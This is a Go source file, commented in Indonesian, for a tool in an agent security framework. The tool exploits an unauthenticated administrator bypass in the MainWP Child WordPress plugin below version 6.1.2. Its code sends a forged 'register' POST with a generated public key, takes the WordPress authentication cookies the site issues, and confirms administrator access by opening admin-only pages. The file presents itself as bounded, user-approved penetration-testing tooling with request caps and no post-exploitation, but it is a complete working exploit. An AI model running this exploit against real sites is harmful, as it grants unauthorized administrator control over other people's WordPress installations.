package tools

// mainwp_register — reproduksi bypass autentikasi MainWP Child < 6.1.2
// (registrasi situs tanpa password → sesi administrator tanpa autentikasi).
//
// EKSPLOITASI NATIVE, BOUNDED (DESIGN/SECURITY.md §8):
//   - RiskLevel=high → gate manifest M-A (persetujuan user per task).
//   - Satu POST form-urlencoded ke root situs: function=register,
//     user=<satu login yang disebut user>, pubkey=<kunci publik RSA-2048
//     yang DIBANGUN tool>. Tidak ada perintah, file, query, atau URL yang
//     direlay model: model hanya memilih target dan SATU nama login —
//     bukan korpus tebakan kredensial.
//   - Pasangan kunci dibangun di memori dan kunci PRIVAT DIBUANG: bypass
//     tidak membutuhkannya, dan menyimpannya akan menjadi artefak
//     kredensial (persistence). Hanya kunci publik yang dikirim.
//   - Field `server` (URL dashboard) sengaja TIDAK dikirim: tidak
//     diperlukan untuk rantai ini dan akan meninggalkan URL dashboard
//     palsu di opsi target.
//   - Konfirmasi berlapis, bukan satu sinyal:
//     1. respons `<mainwp>base64(json)</mainwp>` dengan `register=OK`;
//     2. Set-Cookie cookie autentikasi WordPress terbit
//        (`wordpress_logged_in_*`, ditambah `wordpress_<hash>` pada situs
//        non-SSL atau `wordpress_sec_*` pada situs SSL);
//     3. cookie itu membuka halaman KHUSUS admin (users.php,
//        options-general.php) dengan marker UI admin;
//     4. kontrol: halaman yang sama TANPA cookie tidak memberi marker itu
//        (cache/proxy yang menyajikan halaman admin ke anonim → tolak).
//     Cookie yang terbit tapi tidak lolos (3) atau (4) dihitung
//     `unverified_sessions` dan TIDAK dilaporkan sebagai temuan.
//   - Tidak ada post-exploitation: tool tidak mengubah apa pun, tidak
//     membaca file, dan tidak menyimpan nilai cookie (hanya namanya).
//     Efek samping yang jujur: opsi `mainwp_child_pubkey` target terisi,
//     jadi percobaan berikutnya ditolak — REG_ERROR2 bila Password
//     Authentication aktif, REG_ERROR10 bila nonaktif — sampai plugin
//     di-reset. Keduanya dilaporkan sebagai "child sudah terhubung", bukan
//     sebagai kegagalan konfirmasi.
//   - Cap request keras per target; preview ≤ 500 karakter.

import (
	"context"
	"crypto/rand"
	"crypto/rsa"
	"crypto/x509"
	"encoding/base64"
	"encoding/json"
	"encoding/pem"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"path/filepath"
	"regexp"
	"sort"
	"strconv"
	"strings"
	"time"

	"agent1337/internal/registry"
)

const (
	// mainwpMaxReqPerTarget: anggaran request per target. Biaya pass penuh
	// yang DIJAMIN muat (TestMainWPCapCoversFullPass menjaga sinkron):
	//
	//	GET root (reachability + fingerprint)             = 1
	//	POST register                                     = 1
	//	GET users.php dengan cookie                       = 1
	//	GET options-general.php dengan cookie             = 1
	//	GET users.php TANPA cookie (kontrol)              = 1
	//	GET readme.txt (hanya bila register gagal)        = 1
	//	------------------------------------------------------
	//	total                                            = 6
	//
	// Cap 8 menyisakan ruang kepala. Cap membatasi trafik (anti-spam),
	// bukan menjamin enumerasi; urutan tetap → deterministik.
	mainwpMaxReqPerTarget = 8

	mainwpPreviewLen = 500

	// mainwpRegisterAction: aksi dispatcher MainWP Child. Nilai tetap.
	mainwpRegisterAction = "register"

	// mainwpDefaultUser: login yang diuji bila param `user` kosong.
	mainwpDefaultUser = "admin"

	// mainwpKeyBits: ukuran kunci RSA yang dikirim sebagai `pubkey`.
	// 2048 sama dengan dashboard MainWP asli; kunci privat dibuang.
	mainwpKeyBits = 2048

	// mainwpAdminUsers / mainwpAdminOptions: dua halaman yang HANYA bisa
	// dibuka capability administrator (editor mendapat "not allowed").
	mainwpAdminUsers   = "/wp-admin/users.php"
	mainwpAdminOptions = "/wp-admin/options-general.php"
	mainwpReadmePath   = "/wp-content/plugins/mainwp-child/readme.txt"
)

// mainwpUserRe membatasi nama login ke charset yang wajar. Model hanya
// boleh menyebut NAMA; nilai lain ditolak keras, bukan dibersihkan diam-diam.
var mainwpUserRe = regexp.MustCompile(`^[A-Za-z0-9._@-]{1,60}$`)

// mainwpWrapRe menangkap pembungkus respons plugin:
// `die('<mainwp>' . base64_encode(wp_json_encode($info)) . '</mainwp>')`.
// base64 standar; padding opsional supaya body yang terpotong tetap aman.
var mainwpWrapRe = regexp.MustCompile(`(?s)<mainwp>\s*([A-Za-z0-9+/]+={0,2})\s*</mainwp>`)

// mainwpStableTagRe membaca versi dari readme.txt plugin.
var mainwpStableTagRe = regexp.MustCompile(`(?im)^\s*Stable tag:\s*([0-9]+(?:\.[0-9]+){1,3})\s*$`)

// mainwpAssetRe membaca `?ver=` dari aset plugin di HTML (fingerprint
// cadangan bila readme tidak tersedia).
var mainwpAssetRe = regexp.MustCompile(`(?i)mainwp-child/[^"'\s]*[?&]ver=([0-9]+(?:\.[0-9]+){1,3})`)

// mainwpRegisterResp hasil parse pembungkus respons register.
type mainwpRegisterResp struct {
	register  string
	user      string
	uniqueID  string
	version   string
	wpVersion string
	errMsg    string
	errCode   string
}

// mainwpParseRegister mendekode `<mainwp>base64</mainwp>` → JSON. Aman
// untuk body sembarang: pembungkus tidak ada / base64 rusak / JSON rusak
// semuanya menghasilkan false, bukan panic.
func mainwpParseRegister(body string) (mainwpRegisterResp, bool) {
	m := mainwpWrapRe.FindStringSubmatch(body)
	if m == nil {
		return mainwpRegisterResp{}, false
	}
	raw, err := base64.StdEncoding.DecodeString(m[1])
	if err != nil {
		return mainwpRegisterResp{}, false
	}
	var v map[string]any
	if err := json.Unmarshal(raw, &v); err != nil {
		return mainwpRegisterResp{}, false
	}
	str := func(key string) string {
		s, _ := v[key].(string)
		return s
	}
	return mainwpRegisterResp{
		register:  str("register"),
		user:      str("user"),
		uniqueID:  str("uniqueId"),
		version:   str("version"),
		wpVersion: str("wpversion"),
		errMsg:    str("error"),
		errCode:   str("error_code"),
	}, true
}

// mainwpVersion versi plugin hasil fingerprint.
type mainwpVersion struct {
	raw                 string
	major, minor, patch int
}

func mainwpParseVersion(s string) (mainwpVersion, bool) {
	parts := strings.Split(strings.TrimSpace(s), ".")
	if len(parts) < 2 || len(parts) > 4 {
		return mainwpVersion{}, false
	}
	nums := make([]int, 0, len(parts))
	for _, p := range parts {
		n, err := strconv.Atoi(p)
		if err != nil || n < 0 {
			return mainwpVersion{}, false
		}
		nums = append(nums, n)
	}
	v := mainwpVersion{raw: strings.Join(parts, "."), major: nums[0], minor: nums[1]}
	if len(nums) > 2 {
		v.patch = nums[2]
	}
	return v, true
}

// mainwpVersionAffected: rentang dari advisory — < 6.1.2 rentan, 6.1.2
// memperbaiki jalur register tanpa password. Versi saja BUKAN bukti
// kerentanan: ia hanya gerbang fingerprint/penjelasan.
func mainwpVersionAffected(v mainwpVersion) bool {
	switch {
	case v.major < 6:
		return true
	case v.major > 6:
		return false
	case v.minor < 1:
		return true
	case v.minor > 1:
		return false
	default:
		return v.patch < 2
	}
}

// mainwpVersionFromBody mencari versi di readme.txt lalu di aset HTML.
func mainwpVersionFromBody(body string) (mainwpVersion, bool) {
	if m := mainwpStableTagRe.FindStringSubmatch(body); m != nil {
		return mainwpParseVersion(m[1])
	}
	if m := mainwpAssetRe.FindStringSubmatch(body); m != nil {
		return mainwpParseVersion(m[1])
	}
	return mainwpVersion{}, false
}

// mainwpAdminSession: bukti sesi ADMIN, bukan sekadar "login".
//   - status 200 (bukan redirect ke wp-login);
//   - admin bar + admin menu dirender (halaman admin sungguhan);
//   - bukan form login (`name="log"`);
//   - bukan halaman penolakan capability (editor akan kena ini).
func mainwpAdminSession(status int, body string) bool {
	if status != 200 {
		return false
	}
	if !strings.Contains(body, `id="wpadminbar"`) || !strings.Contains(body, `id="adminmenu"`) {
		return false
	}
	if strings.Contains(body, `name="log"`) {
		return false
	}
	return exploitIndexFold(body, "not allowed to access") < 0
}

// mainwpAuthCookieName melaporkan apakah nama cookie adalah cookie
// autentikasi WordPress. Bentuknya bergantung pada skema situs:
//
//	wordpress_logged_in_<hash>  selalu diterbitkan
//	wordpress_<hash>            AUTH_COOKIE — situs non-SSL
//	wordpress_sec_<hash>        SECURE_AUTH_COOKIE — situs SSL
//
// `wordpress_test_cookie` (path /wp-admin, isi "WP Cookie check") bukan
// kredensial dan harus ditolak; tanpa pengecualian ini, situs mana pun
// akan tampak menerbitkan "cookie autentikasi".
func mainwpAuthCookieName(name string) bool {
	if strings.HasPrefix(name, "wordpress_test_cookie") {
		return false
	}
	return strings.HasPrefix(name, "wordpress_")
}

// mainwpCookieNames: nama cookie autentikasi WordPress (nilai TIDAK
// pernah disimpan atau dikutip — itu kredensial).
func mainwpCookieNames(cookies []*http.Cookie) []string {
	var out []string
	seen := map[string]bool{}
	for _, c := range cookies {
		if c == nil || c.Value == "" {
			continue
		}
		n := c.Name
		if !mainwpAuthCookieName(n) {
			continue
		}
		if seen[n] {
			continue
		}
		seen[n] = true
		out = append(out, n)
	}
	sort.Strings(out)
	return out
}

// mainwpCookieHeader merangkai header Cookie dari nama+nilai cookie.
func mainwpCookieHeader(cookies []*http.Cookie) string {
	var parts []string
	for _, c := range cookies {
		if c == nil || c.Value == "" {
			continue
		}
		if !mainwpAuthCookieName(c.Name) {
			continue
		}
		parts = append(parts, c.Name+"="+c.Value)
	}
	return strings.Join(parts, "; ")
}

// mainwpBuildPublicKey membangun pasangan RSA-2048 di memori dan
// mengembalikan HANYA kunci publik dalam PEM PKIX. Kunci privat tidak
// pernah dikembalikan, disimpan, atau dicatat.
func mainwpBuildPublicKey() (string, error) {
	key, err := rsa.GenerateKey(rand.Reader, mainwpKeyBits)
	if err != nil {
		return "", err
	}
	der, err := x509.MarshalPKIXPublicKey(&key.PublicKey)
	if err != nil {
		return "", err
	}
	return string(pem.EncodeToMemory(&pem.Block{Type: "PUBLIC KEY", Bytes: der})), nil
}

// mainwpPostForm POST form-urlencoded yang menghitung anggaran request
// dan mengembalikan Set-Cookie untuk verifikasi sesi.
func mainwpPostForm(ctx context.Context, c *vulnClient, target, form string, used *int, cap int) (int, string, []*http.Cookie, error) {
	if *used >= cap {
		return 0, "", nil, errExploitBudget
	}
	*used++
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, target, strings.NewReader(form))
	if err != nil {
		return 0, "", nil, err
	}
	req.ContentLength = int64(len(form))
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	ua := c.ua
	if ua == "" {
		ua = exploitUA
	}
	req.Header.Set("User-Agent", ua)
	resp, err := c.h.Do(req)
	if err != nil {
		return 0, "", nil, err
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(io.LimitReader(resp.Body, exploitMaxBody))
	return resp.StatusCode, string(body), resp.Cookies(), nil
}

// mainwpGetCookie GET dengan header Cookie opsional (kosong = anonim,
// dipakai untuk kontrol).
func mainwpGetCookie(ctx context.Context, c *vulnClient, rawurl, cookie string, used *int, cap int) (int, string, error) {
	if *used >= cap {
		return 0, "", errExploitBudget
	}
	*used++
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, rawurl, nil)
	if err != nil {
		return 0, "", err
	}
	ua := c.ua
	if ua == "" {
		ua = exploitUA
	}
	req.Header.Set("User-Agent", ua)
	if cookie != "" {
		req.Header.Set("Cookie", cookie)
	}
	resp, err := c.h.Do(req)
	if err != nil {
		return 0, "", err
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(io.LimitReader(resp.Body, exploitMaxBody))
	return resp.StatusCode, string(body), nil
}

// mainwpSiteURL menormalkan target ke root situs: path dibuang supaya
// POST `function=register` mendarat di halaman yang memuat plugin.
func mainwpSiteURL(rawurl string) (string, error) {
	u, err := url.Parse(rawurl)
	if err != nil || u.Scheme == "" || u.Host == "" {
		return "", fmt.Errorf("URL tidak valid")
	}
	return u.Scheme + "://" + u.Host + "/", nil
}

// mainwpPreview membersihkan kutipan respons untuk laporan.
func mainwpPreview(body string) string {
	return exploitPrintable(strings.TrimSpace(body), mainwpPreviewLen)
}

// MainWPRegister membuat tool `mainwp_register`.
func MainWPRegister() *registry.Tool {
	return &registry.Tool{
		Name:        "mainwp_register",
		Version:     "1.0.0",
		Category:    "web",
		Kind:        registry.KindScanner,
		RiskLevel:   registry.RiskHigh,
		InputKind:   registry.InputNetwork,
		MitreID:     "T1190",
		MitreName:   "Exploit Public-Facing Application",
		ChainStates: []string{"confirmed", "admin_session"},
		MaxTargets:  exploitMaxTargets,
		Description: "Reproduce the MainWP Child < 6.1.2 unauthenticated administrator bypass (no CVE assigned at time of writing) on user-approved WordPress sites: one tool-built form POST calls function=register with a single named login and an RSA-2048 public key the tool generates and whose private half is discarded, so a child site with Password Authentication disabled issues WordPress authentication cookies for that user. Confirmation is layered and requires all of: a register=OK response, authentication cookies actually issued, those cookies opening administrator-only pages with admin UI markers, and the same pages NOT being accessible without the cookies. Cookies are never stored or quoted (names only); the tool performs no post-exploitation, no file access, and no cleanup of the target. Hard request cap per target. Requires user approval.",
		Params: []registry.Param{
			{Name: "targets", Type: registry.ParamURL, Required: true,
				Description: "WordPress site URL(s) with MainWP Child installed, http(s)://host[:port]/path (user-defined targets only); the register POST goes to the site root; may reference a previous task with task:<task_id>"},
			{Name: "user", Type: registry.ParamString, Default: mainwpDefaultUser,
				Description: "Single administrator login name to test on your own site (not a wordlist — no credential guessing). Default: admin"},
			{Name: "timeout_ms", Type: registry.ParamInt, Default: int64(15000), Min: i64(500), Max: i64(30000),
				Description: "Per-request timeout in milliseconds; the successful register response includes a stats sync, so give it headroom"},
		},
		Run: runMainWPRegister,
	}
}

// mainwpResult satu baris artifact mainwp_register.jsonl.
type mainwpResult struct {
	Target        string `json:"target"`
	State         string `json:"state,omitempty"` // confirmed | none
	User          string `json:"user,omitempty"`
	PluginVersion string `json:"plugin_version,omitempty"`
	WPVersion     string `json:"wp_version,omitempty"`
	ErrorCode     string `json:"error_code,omitempty"`
	Cookies       string `json:"cookies,omitempty"` // NAMA saja, bukan nilai
	Evidence      string `json:"evidence,omitempty"`
	Preview       string `json:"preview,omitempty"`
	Requests      int    `json:"requests"`
	Note          string `json:"note,omitempty"`
}

type mainwpOutcome struct {
	result   mainwpResult
	rows     []registry.Row
	counters map[string]int64
}

func runMainWPRegister(ctx context.Context, in registry.Input, ev registry.Emitter) (registry.Output, error) {
	urls, err := exploitTargets(in.Params, ev)
	if err != nil {
		return registry.Output{}, err
	}
	if len(urls) == 0 {
		return registry.Output{}, fmt.Errorf("targets kosong")
	}

	timeoutMs := intParam(in.Params, "timeout_ms", 15000)
	if timeoutMs < 500 {
		timeoutMs = 500
	}
	if timeoutMs > 30000 {
		timeoutMs = 30000
	}

	user := strings.TrimSpace(strParam(in.Params, "user", mainwpDefaultUser))
	if user == "" {
		user = mainwpDefaultUser
	}
	if !mainwpUserRe.MatchString(user) {
		return registry.Output{}, fmt.Errorf("user %q tidak valid (hanya huruf, angka, titik, garis bawah, @, dan -)", user)
	}

	client := newExploitClient()
	client.h.Timeout = time.Duration(timeoutMs) * time.Millisecond

	counters := map[string]int64{}
	var results []mainwpResult
	var samples []string
	for i, target := range urls {
		if err := ctx.Err(); err != nil {
			return registry.Output{}, fmt.Errorf("dibatalkan")
		}
		ev.Progress(int64(i), int64(len(urls)))
		oc := mainwpOne(ctx, client, target, user)
		for k, v := range oc.counters {
			counters[k] += v
			ev.Counter(k, v)
		}
		for _, r := range oc.rows {
			ev.Row(r)
		}
		results = append(results, oc.result)
		if oc.result.State == "confirmed" && len(samples) < 20 {
			samples = append(samples, fmt.Sprintf("confirmed bypass autentikasi MainWP Child @ %s (user=%s) — sesi administrator terbukti",
				oc.result.Target, oc.result.User))
		}
		if oc.result.PluginVersion != "" && len(samples) < 20 {
			samples = append(samples, fmt.Sprintf("MainWP Child %s @ %s (fingerprint; versi saja bukan bukti)",
				oc.result.PluginVersion, oc.result.Target))
		}
	}
	ev.Progress(1, 1)

	if len(samples) == 0 {
		samples = append(samples, "tidak ada bypass autentikasi MainWP Child yang terkonfirmasi")
	}

	notes := []string{
		"Eksploitasi BOUNDED: satu POST `function=register` dengan kunci publik RSA-2048 yang dibangun tool — tidak ada perintah, file, query, atau URL yang direlay model; model hanya menyebut SATU nama login (bukan wordlist)",
		"kunci privat dibuang setelah pembangkitan dan field `server` (URL dashboard) tidak dikirim — bypass tidak membutuhkannya dan keduanya akan meninggalkan artefak kredensial/URL palsu di target",
		"konfirmasi berlapis: respons register=OK + cookie autentikasi terbit + halaman khusus admin terbuka DENGAN cookie + halaman yang sama TIDAK terbuka TANPA cookie",
		"nilai cookie tidak pernah disimpan atau dikutip (hanya namanya); tidak ada post-exploitation dan tidak ada pembersihan target",
		fmt.Sprintf("cap keras %d request/target, %d target", mainwpMaxReqPerTarget, exploitMaxTargets),
		"efek samping yang jujur: bila berhasil, opsi mainwp_child_pubkey target terisi sehingga percobaan berikutnya mendapat REG_ERROR2 sampai plugin di-reset",
	}

	var artifacts []registry.ArtifactRef
	if in.Workdir != "" {
		path := filepath.Join(in.Workdir, "mainwp_register.jsonl")
		if err := writeJSONL(path, results); err != nil {
			ev.Log("warn", "gagal menulis mainwp_register.jsonl: "+err.Error())
		} else {
			artifacts = append(artifacts, exploitArtifactRef(in.Workdir, "mainwp_register.jsonl", len(results)))
		}
	}

	return registry.Output{
		Summary: registry.SummarySpec{
			Tool: "mainwp_register", Status: "ok",
			Counters: counters,
			Samples:  samples,
			Notes:    notes,
		},
		Artifacts: artifacts,
	}, nil
}

// mainwpOne memproses satu target: reachability/fingerprint → register →
// verifikasi sesi berlapis. Deterministik: urutan request tetap.
func mainwpOne(ctx context.Context, c *vulnClient, target, user string) mainwpOutcome {
	oc := mainwpOutcome{counters: map[string]int64{}}
	oc.result = mainwpResult{Target: target, User: user}
	used := 0
	finish := func() mainwpOutcome {
		oc.result.Requests = used
		return oc
	}
	fail := func(msg string) mainwpOutcome {
		oc.result.State = "none"
		oc.result.Note = msg
		oc.counters["errors"]++
		oc.rows = append(oc.rows, registry.Row{Target: target, State: "error", Detail: sanitizeDetail(msg)})
		return finish()
	}
	note := func(msg string) {
		if oc.result.Note == "" {
			oc.result.Note = msg
		} else {
			oc.result.Note += "; " + msg
		}
	}

	site, err := mainwpSiteURL(target)
	if err != nil {
		return fail("URL target tidak valid")
	}

	// Baseline: reachability + fingerprint kesempatan pertama.
	_, base, err := mainwpGetCookie(ctx, c, site, "", &used, mainwpMaxReqPerTarget)
	if err != nil {
		return fail("baseline tidak dapat diambil (target mati/timeout?)")
	}
	if v, ok := mainwpVersionFromBody(base); ok {
		oc.result.PluginVersion = v.raw
	}

	// Kunci publik: dibangun tool, kunci privat langsung tidak dipakai lagi.
	pub, err := mainwpBuildPublicKey()
	if err != nil {
		return fail("gagal membangun kunci RSA: " + err.Error())
	}

	form := url.Values{}
	form.Set("function", mainwpRegisterAction)
	form.Set("user", user)
	form.Set("pubkey", pub)
	status, body, cookies, err := mainwpPostForm(ctx, c, site, form.Encode(), &used, mainwpMaxReqPerTarget)
	if err != nil {
		if err == errExploitBudget {
			note("anggaran request habis sebelum register dikirim")
			oc.result.State = "none"
			return finish()
		}
		return fail("register POST gagal (target mati/timeout?) — cookie yang mungkin sudah terbit tidak terlihat")
	}

	resp, wrapped := mainwpParseRegister(body)
	if !wrapped {
		oc.result.State = "none"
		note(fmt.Sprintf("respons tidak memakai pembungkus <mainwp> (status=%d) — plugin tidak aktif atau permintaan tidak sampai ke dispatcher", status))
		oc.result.Preview = mainwpPreview(body)
		return finish()
	}
	if resp.version != "" {
		oc.result.PluginVersion = resp.version
	}
	oc.result.WPVersion = resp.wpVersion
	oc.result.ErrorCode = resp.errCode

	if resp.register != "OK" {
		oc.result.State = "none"
		oc.result.Preview = mainwpPreview(body)
		oc.counters["register_rejected"]++
		note(mainwpRejectNote(resp))
		// Fingerprint cadangan: readme plugin, hanya saat register ditolak.
		if oc.result.PluginVersion == "" {
			if _, readme, rerr := mainwpGetCookie(ctx, c, site+strings.TrimPrefix(mainwpReadmePath, "/"), "", &used, mainwpMaxReqPerTarget); rerr == nil {
				if v, ok := mainwpVersionFromBody(readme); ok {
					oc.result.PluginVersion = v.raw
					if !mainwpVersionAffected(v) {
						note("plugin " + v.raw + " sudah dipatch (>= 6.1.2)")
					}
				}
			}
		}
		oc.rows = append(oc.rows, registry.Row{
			Target: target, State: "none",
			Detail: sanitizeDetail("register ditolak" + mainwpCodeSuffix(resp.errCode)),
		})
		return finish()
	}

	oc.counters["register_ok"]++
	names := mainwpCookieNames(cookies)
	if len(names) == 0 {
		oc.counters["unverified_sessions"]++
		oc.result.State = "none"
		oc.result.Preview = mainwpPreview(body)
		note("register=OK tetapi tidak ada cookie autentikasi yang terbit — tidak dilaporkan sebagai temuan")
		oc.rows = append(oc.rows, registry.Row{
			Target: target, State: "none",
			Detail: sanitizeDetail("register=OK tanpa Set-Cookie autentikasi (kemungkinan cookie di-set untuk respons lain)"),
		})
		return finish()
	}
	oc.counters["cookies_issued"]++
	oc.result.Cookies = strings.Join(names, ",")
	oc.result.Preview = mainwpPreview(body)

	// (3) Halaman khusus admin DENGAN cookie.
	cookieHdr := mainwpCookieHeader(cookies)
	adminOK := true
	evidence := make([]string, 0, 2)
	for _, p := range []string{mainwpAdminUsers, mainwpAdminOptions} {
		st, page, gerr := mainwpGetCookie(ctx, c, site+strings.TrimPrefix(p, "/"), cookieHdr, &used, mainwpMaxReqPerTarget)
		if gerr != nil || !mainwpAdminSession(st, page) {
			adminOK = false
			evidence = append(evidence, fmt.Sprintf("%s=TIDAK", p))
			continue
		}
		evidence = append(evidence, fmt.Sprintf("%s=OK", p))
	}

	// (4) Kontrol: halaman yang sama TANPA cookie harus tertutup.
	ctrlSt, ctrlBody, ctrlErr := mainwpGetCookie(ctx, c, site+strings.TrimPrefix(mainwpAdminUsers, "/"), "", &used, mainwpMaxReqPerTarget)
	controlClosed := ctrlErr != nil || !mainwpAdminSession(ctrlSt, ctrlBody)
	evidence = append(evidence, fmt.Sprintf("kontrol_tanpa_cookie=%s", boolWord(controlClosed, "tertutup", "TERBUKA")))

	if !adminOK || !controlClosed {
		oc.counters["unverified_sessions"]++
		oc.result.State = "none"
		note("cookie terbit tetapi verifikasi sesi admin gagal (" + strings.Join(evidence, ", ") + ") — tidak dilaporkan sebagai temuan")
		oc.rows = append(oc.rows, registry.Row{
			Target: target, State: "none",
			Detail: sanitizeDetail("sesi tidak terverifikasi: " + strings.Join(evidence, ", ")),
		})
		return finish()
	}

	oc.result.State = "confirmed"
	oc.result.Evidence = "register=OK + cookie autentikasi terbit + halaman admin terbuka dengan cookie dan tertutup tanpa cookie"
	oc.counters["confirmed"]++
	oc.rows = append(oc.rows, registry.Row{
		Target: target, State: "confirmed",
		Detail: sanitizeDetail(fmt.Sprintf("MainWP Child: registrasi tanpa password → sesi administrator (user=%s, plugin=%s)", user, mainwpVerOrUnknown(oc.result.PluginVersion))),
		Extra: extraJSON(map[string]any{
			"user":           user,
			"plugin_version": oc.result.PluginVersion,
			"wp_version":     oc.result.WPVersion,
			"cookies":        names,
		}),
	})
	oc.counters["admin_session"]++
	oc.rows = append(oc.rows, registry.Row{
		Target: target, State: "admin_session",
		Detail: sanitizeDetail("sesi administrator terverifikasi: " + strings.Join(evidence, ", ")),
		Extra:  extraJSON(map[string]any{"user": user, "cookies": names, "checks": evidence}),
	})
	return finish()
}

// mainwpRejectNote menjelaskan kode penolakan plugin tanpa menebak.
func mainwpRejectNote(resp mainwpRegisterResp) string {
	msg := "register ditolak"
	if resp.errCode != "" {
		msg += " (" + resp.errCode + ")"
	}
	switch resp.errCode {
	case "REG_ERROR7", "reconnect_failed":
		msg += " — Password Authentication aktif atau Unique Security ID diwajibkan (versi >= 6.1.2 selalu menuntut salah satunya)"
	case "REG_ERROR2", "REG_ERROR10":
		msg += " — child sudah terhubung; reset plugin diperlukan sebelum uji ulang"
	case "REG_ERROR8":
		msg += " — login administrator tidak ada di situs ini"
	case "REG_ERROR9":
		msg += " — user ada tetapi bukan administrator"
	case "REG_ERROR3", "REG_ERROR4":
		msg += " — Unique Security ID diwajibkan dan tidak cocok"
	}
	return msg
}

func mainwpCodeSuffix(code string) string {
	if code == "" {
		return ""
	}
	return " (" + code + ")"
}

func mainwpVerOrUnknown(v string) string {
	if v == "" {
		return "tidak diketahui"
	}
	return v
}

func boolWord(b bool, yes, no string) string {
	if b {
		return yes
	}
	return no
}
